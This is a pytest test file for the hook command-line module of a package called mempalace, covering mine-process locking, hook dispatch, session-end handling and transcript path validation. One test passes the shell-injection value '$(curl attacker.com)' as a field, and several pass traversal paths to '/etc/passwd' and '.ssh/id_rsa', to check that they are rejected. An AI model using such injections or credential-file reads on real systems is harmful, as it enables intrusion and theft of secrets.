    """Write ``body`` into the per-target slot for ``cmd`` under ``pid_dir``."""
    from mempalace.hooks_cli import _pid_file_for_cmd

    with patch("mempalace.hooks_cli._MINE_PID_DIR", pid_dir):
        slot = _pid_file_for_cmd(cmd)
    slot.parent.mkdir(parents=True, exist_ok=True)
    slot.write_text(body)
    return slot


def test_mine_already_running_no_file(tmp_path):
    """Returns False when no per-target slot exists."""
    cmd = ["mempalace", "mine", "/tmp/x", "--mode", "projects"]
    with patch("mempalace.hooks_cli._MINE_PID_DIR", tmp_path / "mine_pids"):
        assert _mine_already_running(cmd) is False


def test_mine_already_running_dead_pid(tmp_path):
    """Returns False when the slot's recorded PID is no longer alive."""
    pid_dir = tmp_path / "mine_pids"
    cmd = ["mempalace", "mine", "/tmp/x", "--mode", "projects"]
    _seed_slot(pid_dir, cmd, "999999999")  # almost certainly not a real PID
    with patch("mempalace.hooks_cli._MINE_PID_DIR", pid_dir):
        assert _mine_already_running(cmd) is False


def test_mine_already_running_live_pid(tmp_path):
    """Returns True when the slot's recorded PID is alive (new {pid ts} format)."""
    import time as _time

    pid_dir = tmp_path / "mine_pids"
    cmd = ["mempalace", "mine", "/tmp/x", "--mode", "projects"]
    # Use a recent timestamp so the default 2 h timeout does not trigger.
    _seed_slot(pid_dir, cmd, f"{os.getpid()} {int(_time.time())}")
    with patch("mempalace.hooks_cli._MINE_PID_DIR", pid_dir):
        assert _mine_already_running(cmd) is True


def test_mine_already_running_live_pid_bare_format(tmp_path):
    """Old bare-PID format uses file mtime for the stale-by-age check."""
    pid_dir = tmp_path / "mine_pids"
    cmd = ["mempalace", "mine", "/tmp/x", "--mode", "projects"]
    _seed_slot(pid_dir, cmd, str(os.getpid()))  # old format: bare PID
    with patch("mempalace.hooks_cli._MINE_PID_DIR", pid_dir):
        assert _mine_already_running(cmd) is True


def test_mine_already_running_bare_pid_old_mtime_is_stale(tmp_path):
    """Old bare-PID slots are reclaimed once their file mtime exceeds timeout."""
    import time as _time

    pid_dir = tmp_path / "mine_pids"
    cmd = ["mempalace", "mine", "/tmp/x", "--mode", "projects"]
    slot = _seed_slot(pid_dir, cmd, str(os.getpid()))
    old_mtime = _time.time() - 3601
    os.utime(slot, (old_mtime, old_mtime))
    with (
        patch("mempalace.hooks_cli._MINE_PID_DIR", pid_dir),
        patch.dict("os.environ", {"MEMPALACE_MINE_TIMEOUT_HOURS": "1"}),
    ):
        assert _mine_already_running(cmd) is False


def test_mine_already_running_malformed_timestamp_is_stale(tmp_path):
    """Malformed timestamps fail soft instead of crashing hook execution."""
    pid_dir = tmp_path / "mine_pids"
    cmd = ["mempalace", "mine", "/tmp/x", "--mode", "projects"]
    _seed_slot(pid_dir, cmd, f"{os.getpid()} not-a-timestamp")
    with patch("mempalace.hooks_cli._MINE_PID_DIR", pid_dir):
        assert _mine_already_running(cmd) is False


def test_mine_slot_timeout_invalid_env_disables_timeout():
    """Invalid MEMPALACE_MINE_TIMEOUT_HOURS disables stale-by-age checks."""
    from mempalace.hooks_cli import _mine_slot_timeout_secs

    with patch.dict("os.environ", {"MEMPALACE_MINE_TIMEOUT_HOURS": "nope"}):
        assert _mine_slot_timeout_secs() == 0.0


def test_mine_already_running_live_pid_exceeds_timeout(tmp_path):
    """Returns False when PID is alive but has exceeded the configured timeout (#1552)."""
    import time as _time

    pid_dir = tmp_path / "mine_pids"
    cmd = ["mempalace", "mine", "/tmp/x", "--mode", "projects"]
    # Timestamp far in the past so any positive timeout fires immediately.
    old_ts = int(_time.time()) - 3601  # 1 second past 1-hour mark
    _seed_slot(pid_dir, cmd, f"{os.getpid()} {old_ts}")
    with (
        patch("mempalace.hooks_cli._MINE_PID_DIR", pid_dir),
        patch.dict("os.environ", {"MEMPALACE_MINE_TIMEOUT_HOURS": "1"}),
    ):
        assert _mine_already_running(cmd) is False


def test_mine_already_running_live_pid_within_timeout(tmp_path):
    """Returns True when PID is alive and has NOT exceeded the configured timeout."""
    import time as _time

    pid_dir = tmp_path / "mine_pids"
    cmd = ["mempalace", "mine", "/tmp/x", "--mode", "projects"]
    recent_ts = int(_time.time()) - 60  # only 1 minute old
    _seed_slot(pid_dir, cmd, f"{os.getpid()} {recent_ts}")
    with (
        patch("mempalace.hooks_cli._MINE_PID_DIR", pid_dir),
        patch.dict("os.environ", {"MEMPALACE_MINE_TIMEOUT_HOURS": "2"}),
    ):
        assert _mine_already_running(cmd) is True


def test_mine_already_running_timeout_zero_disables_check(tmp_path):
    """MEMPALACE_MINE_TIMEOUT_HOURS=0 disables the age-based stale check."""
    import time as _time

    pid_dir = tmp_path / "mine_pids"
    cmd = ["mempalace", "mine", "/tmp/x", "--mode", "projects"]
    old_ts = int(_time.time()) - 86400  # 24 hours ago — stale under any non-zero timeout
    _seed_slot(pid_dir, cmd, f"{os.getpid()} {old_ts}")
    with (
        patch("mempalace.hooks_cli._MINE_PID_DIR", pid_dir),
        patch.dict("os.environ", {"MEMPALACE_MINE_TIMEOUT_HOURS": "0"}),
    ):
        # Timeout disabled — alive PID is always considered running.
        assert _mine_already_running(cmd) is True


def test_mine_already_running_corrupt_file(tmp_path):
    """Returns False when the slot contains non-integer content."""
    pid_dir = tmp_path / "mine_pids"
    cmd = ["mempalace", "mine", "/tmp/x", "--mode", "projects"]
    _seed_slot(pid_dir, cmd, "not-a-pid")
    with patch("mempalace.hooks_cli._MINE_PID_DIR", pid_dir):
        assert _mine_already_running(cmd) is False


def test_mine_already_running_distinct_cmds_independent(tmp_path):
    """Slots are keyed per cmd; an alive entry for cmd A doesn't shadow cmd B."""
    import time as _time

    pid_dir = tmp_path / "mine_pids"
    cmd_a = ["mempalace", "mine", "/tmp/a", "--mode", "projects"]
    cmd_b = ["mempalace", "mine", "/tmp/b", "--mode", "projects"]
    recent_ts = int(_time.time())
    _seed_slot(pid_dir, cmd_a, f"{os.getpid()} {recent_ts}")
    with patch("mempalace.hooks_cli._MINE_PID_DIR", pid_dir):
        assert _mine_already_running(cmd_a) is True
        assert _mine_already_running(cmd_b) is False


# --- _get_mine_targets ---


def test_get_mine_targets_mempal_dir_only(tmp_path):
    """MEMPAL_DIR alone yields a single projects target, expanded/resolved."""
    mempal_dir = tmp_path / "project"
    mempal_dir.mkdir()
    with patch.dict("os.environ", {"MEMPAL_DIR": str(mempal_dir)}):
        targets = _get_mine_targets()
    assert len(targets) == 1
    assert Path(targets[0][0]).resolve() == mempal_dir.resolve()
    assert targets[0][1] == "projects"


def test_get_mine_targets_mempal_dir_tilde(tmp_path):
    """MEMPAL_DIR with a tilde prefix is expanded correctly."""
    mempal_dir = tmp_path / "project"
    mempal_dir.mkdir()
    home = Path.home()
    try:
        rel = mempal_dir.relative_to(home)
    except ValueError:
        pytest.skip("tmp_path is not under home, cannot build ~-relative path")
    tilde_path = "~/" + str(rel)
    with patch.dict("os.environ", {"MEMPAL_DIR": tilde_path}):
        targets = _get_mine_targets()
    assert len(targets) == 1
    assert Path(targets[0][0]).resolve() == mempal_dir.resolve()
    assert targets[0][1] == "projects"


def test_get_mine_targets_no_transcript_target(tmp_path):
    """_get_mine_targets does not emit a convos target for the transcript path.

    Transcript ingestion is owned by _ingest_transcript; emitting it
    here too would double-mine the same JSONL into a different wing on
    every hook fire (#1231 review).
    """
    transcript = tmp_path / "t.jsonl"
    transcript.write_text("")
    with patch.dict("os.environ", {}, clear=True):
        targets = _get_mine_targets()
    assert targets == []


def test_get_mine_targets_only_returns_mempal_dir(tmp_path):
    """When MEMPAL_DIR is set, exactly one projects target — never a convos target."""
    mempal_dir = tmp_path / "project"
    mempal_dir.mkdir()
    with patch.dict("os.environ", {"MEMPAL_DIR": str(mempal_dir)}):
        targets = _get_mine_targets()
    assert len(targets) == 1
    assert targets[0][1] == "projects"


def test_validate_transcript_path_traversal_rejected_jsonl(tmp_path):
    """Path traversal is rejected even when the path has a .jsonl suffix.

    The pre-fix test used "../../etc/passwd" which lacks an extension and
    so was rejected by the suffix gate before the traversal check ever
    fired (Copilot review on #1231). Use a .jsonl path with `..`
    segments to exercise the traversal guard specifically.
    """
    assert _validate_transcript_path("../t.jsonl") is None
    assert _validate_transcript_path("a/../b.jsonl") is None
    assert _validate_transcript_path("/tmp/../etc/t.jsonl") is None


def test_get_mine_targets_empty():
    """Returns empty list when MEMPAL_DIR is unset or invalid."""
    with patch.dict("os.environ", {}, clear=True):
        assert _get_mine_targets() == []


# --- _parse_harness_input ---


def test_parse_harness_input_unknown():
    """Unknown harness should sys.exit(1)."""
    with pytest.raises(SystemExit) as exc_info:
        _parse_harness_input({"session_id": "test"}, "unknown-harness")
    assert exc_info.value.code == 1


def test_parse_harness_input_normalizes_null_transcript_path():
    result = _parse_harness_input({"session_id": "abc-123", "transcript_path": None}, "claude-code")
    assert result["transcript_path"] == ""


def test_parse_harness_input_normalizes_null_session_id():
    result = _parse_harness_input(
        {"session_id": None, "transcript_path": "/tmp/t.jsonl"}, "claude-code"
    )
    assert result["session_id"] == "unknown"


def test_parse_harness_input_valid():
    result = _parse_harness_input(
        {
            "session_id": "abc-123",
            "stop_hook_active": True,
            "transcript_path": "/tmp/t.jsonl",
        },
        "claude-code",
    )
    assert result["session_id"] == "abc-123"
    assert result["stop_hook_active"] is True


# --- hook_stop with OSError on write ---


def test_stop_hook_oserror_on_last_save_read(tmp_path):
    """When last_save_file has invalid content, falls back to 0."""
    transcript = tmp_path / "t.jsonl"
    _write_transcript(
        transcript,
        [{"message": {"role": "user", "content": f"msg {i}"}} for i in range(SAVE_INTERVAL)],
    )
    # Write invalid content to last save file
    (tmp_path / "test_last_save").write_text("not_a_number")
    save_result = {"drawers_filed": 1, "messages_folded": 15, "themes": ["testing"]}
    with patch("mempalace.hooks_cli._save_diary_direct", return_value=save_result):
        result = _capture_hook_output(
            hook_stop,
            {"session_id": "test", "stop_hook_active": False, "transcript_path": str(transcript)},
            state_dir=tmp_path,
        )
    assert "systemMessage" in result
    assert "1 checkpoint saved" in result["systemMessage"]


def test_stop_hook_oserror_on_write(tmp_path):
    """When write to last_save_file fails, hook still outputs correctly."""
    transcript = tmp_path / "t.jsonl"
    _write_transcript(
        transcript,
        [{"message": {"role": "user", "content": f"msg {i}"}} for i in range(SAVE_INTERVAL)],
    )

    def bad_write_text(*args, **kwargs):
        raise OSError("disk full")

    save_result = {"drawers_filed": 1, "messages_folded": 15, "themes": []}
    with patch("mempalace.hooks_cli.STATE_DIR", tmp_path):
        with patch("mempalace.hooks_cli._save_diary_direct", return_value=save_result):
            with patch.object(Path, "write_text", bad_write_text):
                result = _capture_hook_output(
                    hook_stop,
                    {
                        "session_id": "test",
                        "stop_hook_active": False,
                        "transcript_path": str(transcript),
                    },
                    state_dir=tmp_path,
                )
    assert "systemMessage" in result


# --- hook_precompact with MEMPAL_DIR ---


def test_precompact_with_mempal_dir(tmp_path):
    """Precompact runs subprocess.run (sync) when MEMPAL_DIR is set."""
    mempal_dir = tmp_path / "project"
    mempal_dir.mkdir()
    with patch.dict("os.environ", {"MEMPAL_DIR": str(mempal_dir)}):
        with patch("mempalace.hooks_cli.subprocess.run") as mock_run:
            result = _capture_hook_output(
                hook_precompact,
                {"session_id": "test"},
                state_dir=tmp_path,
            )
    assert result == {}
    mock_run.assert_called_once()


def test_precompact_with_mempal_dir_oserror(tmp_path):
    """Precompact handles OSError from subprocess gracefully."""
    mempal_dir = tmp_path / "project"
    mempal_dir.mkdir()
    with patch.dict("os.environ", {"MEMPAL_DIR": str(mempal_dir)}):
        with patch("mempalace.hooks_cli.subprocess.run", side_effect=OSError("fail")):
            result = _capture_hook_output(
                hook_precompact,
                {"session_id": "test"},
                state_dir=tmp_path,
            )
    assert result == {}


def test_precompact_with_timeout(tmp_path):
    """Precompact handles TimeoutExpired gracefully -- still allows."""
    mempal_dir = tmp_path / "project"
    mempal_dir.mkdir()
    with patch.dict("os.environ", {"MEMPAL_DIR": str(mempal_dir)}):
        with patch(
            "mempalace.hooks_cli.subprocess.run",
            side_effect=subprocess.TimeoutExpired(cmd="mine", timeout=60),
        ):
            result = _capture_hook_output(
                hook_precompact, {"session_id": "test"}, state_dir=tmp_path
            )
    assert result == {}


def test_precompact_mines_only_active_transcript(tmp_path, monkeypatch):
    """Precompact ingests the active transcript via _ingest_transcript.

    With no MEMPAL_DIR, _mine_sync is a no-op; the transcript ingest is
    the only mining that should fire, and it goes through Popen
    (background) inside _ingest_transcript. Pre-#1231-review this test
    asserted against subprocess.run, which corresponded to the
    duplicate-mine path that has now been removed.
    """
    transcript = tmp_path / "t.jsonl"
    # _ingest_transcript skips files smaller than 100 bytes, so pad it.
    transcript.write_text("x" * 200)
    monkeypatch.delenv("MEMPAL_DIR", raising=False)
    with patch("mempalace.hooks_cli.subprocess.Popen") as mock_popen:
        with patch("mempalace.hooks_cli.subprocess.run") as mock_run:
            result = _capture_hook_output(
                hook_precompact,
                {"session_id": "test", "transcript_path": str(transcript)},
                state_dir=tmp_path,
            )
    assert result == {}
    mock_run.assert_not_called()
    mock_popen.assert_called_once()
    cmd = mock_popen.call_args[0][0]
    # Mines only the active transcript as convos, into wing "sessions".
    assert str(transcript.resolve()) in cmd
    assert cmd[cmd.index("--mode") + 1] == "convos"
    assert cmd[cmd.index("--wing") + 1] == "sessions"
    # A derived wing: a session filed elsewhere stays there.
    assert "--keep-wing" in cmd


# --- run_hook ---


def test_run_hook_dispatches_session_start(tmp_path):
    """run_hook reads stdin JSON and dispatches to correct handler."""
    stdin_data = json.dumps({"session_id": "run-test"})
    with patch("sys.stdin", io.StringIO(stdin_data)):
        with patch("mempalace.hooks_cli.STATE_DIR", tmp_path):
            with patch("mempalace.hooks_cli._output") as mock_output:
                run_hook("session-start", "claude-code")
    mock_output.assert_called_once_with({})


def test_run_hook_dispatches_stop(tmp_path):
    transcript = tmp_path / "t.jsonl"
    _write_transcript(
        transcript,
        [{"message": {"role": "user", "content": f"msg {i}"}} for i in range(3)],
    )
    stdin_data = json.dumps(
        {
            "session_id": "run-test",
            "stop_hook_active": False,
            "transcript_path": str(transcript),
        }
    )
    with patch("sys.stdin", io.StringIO(stdin_data)):
        with patch("mempalace.hooks_cli.STATE_DIR", tmp_path):
            with patch("mempalace.hooks_cli._output") as mock_output:
                run_hook("stop", "claude-code")
    mock_output.assert_called_once_with({})


def test_run_hook_dispatches_precompact(tmp_path):
    stdin_data = json.dumps({"session_id": "run-test"})
    with patch("sys.stdin", io.StringIO(stdin_data)):
        with patch("mempalace.hooks_cli.STATE_DIR", tmp_path):
            with patch("mempalace.hooks_cli._output") as mock_output:
                run_hook("precompact", "claude-code")
    mock_output.assert_called_once_with({})


# --- auto_save config toggle ---


def test_stop_hook_disabled_by_config(tmp_path):
    """When hooks.auto_save is false in config, stop hook passes through."""
    transcript = tmp_path / "t.jsonl"
    _write_transcript(
        transcript,
        [{"message": {"role": "user", "content": f"msg {i}"}} for i in range(SAVE_INTERVAL)],
    )
    with patch("mempalace.hooks_cli.MempalaceConfig") as mock_cfg_cls:
        mock_cfg_cls.return_value.hooks_auto_save = False
        result = _capture_hook_output(
            hook_stop,
            {
                "session_id": "test",
                "stop_hook_active": False,
                "transcript_path": str(transcript),
            },
            state_dir=tmp_path,
        )
    assert result == {}


def test_stop_hook_enabled_by_default(tmp_path):
    """When auto_save is enabled, stop hook saves silently (systemMessage)."""
    transcript = tmp_path / "t.jsonl"
    _write_transcript(
        transcript,
        [{"message": {"role": "user", "content": f"msg {i}"}} for i in range(SAVE_INTERVAL)],
    )
    save_result = {"drawers_filed": 1, "messages_folded": 3, "themes": ["auto-save"]}
    with patch("mempalace.hooks_cli.MempalaceConfig") as mock_cfg_cls:
        mock_cfg_cls.return_value.hooks_auto_save = True
        mock_cfg_cls.return_value.hook_silent_save = True
        mock_cfg_cls.return_value.hook_desktop_toast = False
        with patch("mempalace.hooks_cli._save_diary_direct", return_value=save_result):
            result = _capture_hook_output(
                hook_stop,
                {
                    "session_id": "test",
                    "stop_hook_active": False,
                    "transcript_path": str(transcript),
                },
                state_dir=tmp_path,
            )
    assert "systemMessage" in result
    assert "1 checkpoint saved" in result["systemMessage"]


def test_precompact_hook_disabled_by_config(tmp_path):
    """When hooks.auto_save is false, precompact hook passes through."""
    with patch("mempalace.hooks_cli.MempalaceConfig") as mock_cfg_cls:
        mock_cfg_cls.return_value.hooks_auto_save = False
        result = _capture_hook_output(
            hook_precompact,
            {"session_id": "test"},
            state_dir=tmp_path,
        )
    assert result == {}


def test_precompact_hook_enabled_by_default(tmp_path):
    """When auto_save is true, precompact mines synchronously then returns {}."""
    with patch("mempalace.hooks_cli.MempalaceConfig") as mock_cfg_cls:
        mock_cfg_cls.return_value.hooks_auto_save = True
        with patch("mempalace.hooks_cli._mine_sync") as mock_mine:
            result = _capture_hook_output(
                hook_precompact,
                {"session_id": "test"},
                state_dir=tmp_path,
            )
    assert result == {}
    mock_mine.assert_called_once()


def test_run_hook_unknown_hook():
    stdin_data = json.dumps({"session_id": "test"})
    with patch("sys.stdin", io.StringIO(stdin_data)):
        with pytest.raises(SystemExit) as exc_info:
            run_hook("nonexistent", "claude-code")
        assert exc_info.value.code == 1


def test_run_hook_invalid_json(tmp_path):
    """Invalid stdin JSON should not crash — falls back to empty dict."""
    with patch("sys.stdin", io.StringIO("not valid json")):
        with patch("mempalace.hooks_cli.STATE_DIR", tmp_path):
            with patch("mempalace.hooks_cli._output") as mock_output:
                run_hook("session-start", "claude-code")
    mock_output.assert_called_once_with({})


# --- Security: transcript_path validation ---


def test_validate_transcript_rejects_path_traversal():
    """Paths with '..' components should be rejected."""
    assert _validate_transcript_path("../../etc/passwd") is None
    assert _validate_transcript_path("../../../.ssh/id_rsa") is None


def test_validate_transcript_rejects_wrong_extension():
    """Only .jsonl and .json extensions are accepted."""
    assert _validate_transcript_path("/tmp/transcript.txt") is None
    assert _validate_transcript_path("/tmp/secret.py") is None
    assert _validate_transcript_path("/home/user/.ssh/id_rsa") is None


def test_validate_transcript_accepts_valid_paths(tmp_path):
    """Valid .jsonl and .json paths should be accepted."""
    jsonl_path = tmp_path / "session.jsonl"
    jsonl_path.touch()
    result = _validate_transcript_path(str(jsonl_path))
    assert result is not None
    assert result.suffix == ".jsonl"

    json_path = tmp_path / "session.json"
    json_path.touch()
    result = _validate_transcript_path(str(json_path))
    assert result is not None
    assert result.suffix == ".json"


def test_validate_transcript_empty_string():
    """Empty transcript path should return None."""
    assert _validate_transcript_path("") is None


def test_count_rejects_traversal_path():
    """_count_human_messages should return 0 for path traversal attempts."""
    assert _count_human_messages("../../etc/passwd") == 0


def test_count_logs_warning_on_rejected_path(tmp_path):
    """_count_human_messages should log a warning when a non-empty path is rejected."""
    with patch("mempalace.hooks_cli.STATE_DIR", tmp_path):
        with patch("mempalace.hooks_cli._log") as mock_log:
            _count_human_messages("../../etc/passwd")
    mock_log.assert_called_once()
    assert "rejected" in mock_log.call_args[0][0].lower()


def test_validate_transcript_accepts_platform_native_path(tmp_path):
    """Validator accepts platform-native paths (backslashes on Windows, slashes on Unix)."""
    session_file = tmp_path / "projects" / "abc123" / "session.jsonl"
    session_file.parent.mkdir(parents=True)
    session_file.touch()
    # Use the OS-native string representation (backslashes on Windows)
    result = _validate_transcript_path(str(session_file))
    assert result is not None
    assert result.suffix == ".jsonl"
    assert result.is_file()


def test_stop_hook_rejects_injected_stop_hook_active(tmp_path):
    """stop_hook_active with shell injection string should not cause pass-through.

    Verifies the injected value is not treated as truthy — the save path runs
    instead of being short-circuited. Mocks _save_diary_direct so we can assert
    it was invoked regardless of silent vs legacy save mode.
    """
    transcript = tmp_path / "t.jsonl"
    _write_transcript(
        transcript,
        [{"message": {"role": "user", "content": f"msg {i}"}} for i in range(SAVE_INTERVAL)],
    )
    with patch(
        "mempalace.hooks_cli._save_diary_direct",
        return_value={"drawers_filed": 1, "messages_folded": 1, "themes": []},
    ) as mock_save:
        _capture_hook_output(
            hook_stop,
            {
                "session_id": "test",
                "stop_hook_active": "$(curl attacker.com)",
                "transcript_path": str(transcript),
            },
            state_dir=tmp_path,
        )
    # The injected value is not "true"/"1"/"yes", so the hook should NOT pass through.
    # Save must have been attempted.
    assert mock_save.called


# --- Absent palace root: hooks must not recreate ~/.mempalace ---
#
# When the user removes ~/.mempalace (e.g. `rm -rf`), that is the strongest
# possible "do not auto-capture" signal. Hooks must short-circuit BEFORE
# touching disk — including before the log-line that previously triggered
# STATE_DIR.mkdir() on its own.


def _redirect_palace_root(monkeypatch, tmp_path):
    """Point PALACE_ROOT and STATE_DIR at a tmp location that does NOT exist."""
    fake_root = tmp_path / "absent-mempalace"
    monkeypatch.setattr(hooks_cli_mod, "PALACE_ROOT", fake_root)
    monkeypatch.setattr(hooks_cli_mod, "STATE_DIR", fake_root / "hook_state")
    monkeypatch.setattr(hooks_cli_mod, "_state_dir_initialized", False)
    # The config dir satisfies the kill-switch too (#148); keep it absent so
    # these tests exercise the "user cleared everything" path.
    monkeypatch.setattr(hooks_cli_mod, "_config_root", lambda: tmp_path / "absent-config")
    return fake_root


def test_hook_stop_does_not_create_palace_dir_when_absent(tmp_path, monkeypatch):
    fake_root = _redirect_palace_root(monkeypatch, tmp_path)
    transcript = tmp_path / "t.jsonl"
    transcript.write_text("")
    buf = io.StringIO()
    with contextlib.redirect_stdout(buf):
        hook_stop(
            {"session_id": "absent", "transcript_path": str(transcript), "stop_hook_active": False},
            "claude-code",
        )
    assert json.loads(buf.getvalue() or "{}") == {}
    assert not fake_root.exists()


# ── session-end hook (#1341) ──────────────────────────────────────────────


def test_run_hook_dispatches_session_end():
    stdin_data = json.dumps({"session_id": "run-test"})
    with patch("sys.stdin", io.StringIO(stdin_data)):
        with patch("mempalace.hooks_cli.hook_session_end") as mock_hook:
            run_hook("session-end", "claude-code")
    mock_hook.assert_called_once_with({"session_id": "run-test"}, "claude-code")


def test_session_end_uses_detached_paths_not_sync_mine(tmp_path):
    """SessionEnd must spawn the detached ingest/auto-ingest and NEVER call the
    synchronous ``_mine_sync``: the foreground SessionEnd budget (~1.5s, which a
    plugin-provided per-hook timeout cannot raise) would kill a synchronous mine
    before it saved anything.
    """
    transcript = tmp_path / "t.jsonl"
    _write_transcript(
        transcript,
        [{"message": {"role": "user", "content": f"msg {i}"}} for i in range(3)],
    )
    last_save_file = tmp_path / "sess_last_save"
    last_save_file.write_text("2", encoding="utf-8")
    with patch("mempalace.hooks_cli.MempalaceConfig") as mock_cfg_cls:
        mock_cfg_cls.return_value.hooks_auto_save = True
        mock_cfg_cls.return_value.hook_desktop_toast = False
        with (
            patch(
                "mempalace.hooks_cli._save_diary_direct",
                return_value={"drawers_filed": 1, "messages_folded": 3, "themes": ["exit"]},
            ) as mock_save,
            patch("mempalace.hooks_cli._ingest_transcript") as mock_ingest,
            patch("mempalace.hooks_cli._maybe_auto_ingest") as mock_auto,
            patch("mempalace.hooks_cli._mine_sync") as mock_sync,
        ):
            result = _capture_hook_output(
                hook_session_end,
                {"session_id": "sess", "transcript_path": str(transcript)},
                state_dir=tmp_path,
            )
    assert result == {}
    expected_path = str(transcript.resolve())
    mock_ingest.assert_called_once_with(expected_path)
    mock_auto.assert_called_once()
    mock_sync.assert_not_called()
    mock_save.assert_called_once_with(
        expected_path, "sess", wing="sessions", toast=False, agent_name="claude"
    )
    # The session is over; its per-session save marker is cleared.
    assert not last_save_file.exists()


def test_session_end_disabled_by_config_clears_marker(tmp_path):
    last_save_file = tmp_path / "sess_last_save"
    last_save_file.write_text("15", encoding="utf-8")
    with patch("mempalace.hooks_cli.MempalaceConfig") as mock_cfg_cls:
        mock_cfg_cls.return_value.hooks_auto_save = False
        with (
            patch("mempalace.hooks_cli._save_diary_direct") as mock_save,
            patch("mempalace.hooks_cli._ingest_transcript") as mock_ingest,
            patch("mempalace.hooks_cli._maybe_auto_ingest") as mock_auto,
        ):
            result = _capture_hook_output(
                hook_session_end,
                {"session_id": "sess", "transcript_path": ""},
                state_dir=tmp_path,
            )
    assert result == {}
    mock_save.assert_not_called()
    mock_ingest.assert_not_called()
    mock_auto.assert_not_called()
    assert not last_save_file.exists()


def test_session_end_defaults_to_saving_when_config_unreadable(tmp_path):
    """A corrupt/unreadable config must not lose the final save: the handler
    defaults to auto-save on (toasts off) instead of crashing the hook."""
    transcript = tmp_path / "t.jsonl"
    _write_transcript(transcript, [{"message": {"role": "user", "content": "hi"}}])
    with patch("mempalace.hooks_cli.MempalaceConfig", side_effect=RuntimeError("corrupt config")):
        with (
            patch(
                "mempalace.hooks_cli._save_diary_direct",
                return_value={"drawers_filed": 1, "messages_folded": 1, "themes": []},
            ) as mock_save,
            patch("mempalace.hooks_cli._ingest_transcript") as mock_ingest,
            patch("mempalace.hooks_cli._maybe_auto_ingest") as mock_auto,
        ):
            result = _capture_hook_output(
                hook_session_end,
                {"session_id": "cfg", "transcript_path": str(transcript)},
                state_dir=tmp_path,
            )
    assert result == {}
    mock_save.assert_called_once()
    mock_ingest.assert_called_once()
    mock_auto.assert_called_once()


def test_session_end_clears_marker_even_if_capture_raises(tmp_path):
    """Marker cleanup runs in a ``finally`` so a failing ingest still cleans up
    and never wedges the per-session marker on."""
    last_save_file = tmp_path / "boom_last_save"
    last_save_file.write_text("5", encoding="utf-8")
    with patch("mempalace.hooks_cli.MempalaceConfig") as mock_cfg_cls:
        mock_cfg_cls.return_value.hooks_auto_save = True
        mock_cfg_cls.return_value.hook_desktop_toast = False
        with (
            patch("mempalace.hooks_cli.STATE_DIR", tmp_path),
            patch(
                "mempalace.hooks_cli._ingest_transcript",
                side_effect=RuntimeError("boom"),
            ),
            patch("mempalace.hooks_cli._output"),
        ):
            with pytest.raises(RuntimeError):
                hook_session_end(
                    {"session_id": "boom", "transcript_path": str(tmp_path / "x.jsonl")},
                    "claude-code",
                )
    assert not last_save_file.exists()


def test_session_end_clears_marker_on_parse_failure(tmp_path):
    """A non-dict payload makes _parse_harness_input raise, but parsing now runs
    inside the try, so the finally still clears the default-session marker
    instead of skipping cleanup entirely."""
    last_save_file = tmp_path / "unknown_last_save"
    last_save_file.write_text("5", encoding="utf-8")
    with (
        patch("mempalace.hooks_cli.STATE_DIR", tmp_path),
        patch("mempalace.hooks_cli._output"),
    ):
        with pytest.raises(AttributeError):
            hook_session_end(["not", "a", "dict"], "claude-code")
    assert not last_save_file.exists()


def test_hook_session_end_does_not_create_palace_dir_when_absent(tmp_path, monkeypatch):
    fake_root = _redirect_palace_root(monkeypatch, tmp_path)
    buf = io.StringIO()
    with contextlib.redirect_stdout(buf):
        hook_session_end({"session_id": "absent", "transcript_path": ""}, "claude-code")
    assert json.loads(buf.getvalue() or "{}") == {}
    assert not fake_root.exists()


def test_session_end_auto_ingest_only_when_no_transcript(tmp_path):
    """auto_save on but no transcript: project mine still fires, transcript-only
    paths are skipped, and the marker is still cleared. Guards against wrapping
    ``_maybe_auto_ingest`` inside the ``if transcript_path`` block by mistake."""
    last_save_file = tmp_path / "sess_last_save"
    last_save_file.write_text("3", encoding="utf-8")
    with patch("mempalace.hooks_cli.MempalaceConfig") as mock_cfg_cls:
        mock_cfg_cls.return_value.hooks_auto_save = True
        mock_cfg_cls.return_value.hook_desktop_toast = False
        with (
            patch("mempalace.hooks_cli._ingest_transcript") as mock_ingest,
            patch("mempalace.hooks_cli._maybe_auto_ingest") as mock_auto,
            patch("mempalace.hooks_cli._save_diary_direct") as mock_save,
            patch("mempalace.hooks_cli._mine_sync") as mock_sync,
        ):
            result = _capture_hook_output(
                hook_session_end,
                {"session_id": "sess", "transcript_path": ""},
                state_dir=tmp_path,
            )
    assert result == {}
    mock_auto.assert_called_once()
    mock_ingest.assert_not_called()
    mock_save.assert_not_called()
    mock_sync.assert_not_called()
    assert not last_save_file.exists()


def test_session_end_rejects_invalid_transcript_path(tmp_path):
    """A traversal / wrong-suffix transcript_path is rejected by the validator:
    no transcript ingest or diary write fires (the independent project mine
    still runs), and the per-session marker is still cleared."""
    last_save_file = tmp_path / "bad_last_save"
    last_save_file.write_text("5", encoding="utf-8")
    with patch("mempalace.hooks_cli.MempalaceConfig") as mock_cfg_cls:
        mock_cfg_cls.return_value.hooks_auto_save = True
        mock_cfg_cls.return_value.hook_desktop_toast = False
        with (
            patch("mempalace.hooks_cli._ingest_transcript") as mock_ingest,
            patch("mempalace.hooks_cli._save_diary_direct") as mock_save,
            patch("mempalace.hooks_cli._maybe_auto_ingest") as mock_auto,
        ):
            result = _capture_hook_output(
                hook_session_end,
                {"session_id": "bad", "transcript_path": "../../etc/passwd"},
                state_dir=tmp_path,
            )
    assert result == {}
    mock_ingest.assert_not_called()
    mock_save.assert_not_called()
    mock_auto.assert_called_once()  # project mine is independent of the transcript
    assert not last_save_file.exists()


def test_session_end_accepts_full_sessionend_payload(tmp_path):
    """The handler tolerates the real Claude Code SessionEnd stdin (reason,
    hook_event_name, cwd) — extra keys ignored, behavior unchanged. Pins the
    contract so a future strict-parse or reason-branching regression is caught."""
    transcript = tmp_path / "t.jsonl"
    _write_transcript(transcript, [{"message": {"role": "user", "content": "hi"}}])
    with patch("mempalace.hooks_cli.MempalaceConfig") as mock_cfg_cls:
        mock_cfg_cls.return_value.hooks_auto_save = True
        mock_cfg_cls.return_value.hook_desktop_toast = False
        with (
            patch(
                "mempalace.hooks_cli._save_diary_direct",
                return_value={"drawers_filed": 1, "messages_folded": 1, "themes": []},
            ),
            patch("mempalace.hooks_cli._ingest_transcript") as mock_ingest,
            patch("mempalace.hooks_cli._maybe_auto_ingest") as mock_auto,
            patch("mempalace.hooks_cli._mine_sync") as mock_sync,
        ):
            result = _capture_hook_output(
                hook_session_end,
                {
                    "session_id": "sess",
                    "transcript_path": str(transcript),
                    "hook_event_name": "SessionEnd",
                    "reason": "logout",
                    "cwd": str(tmp_path),
                },
                state_dir=tmp_path,
            )
    assert result == {}
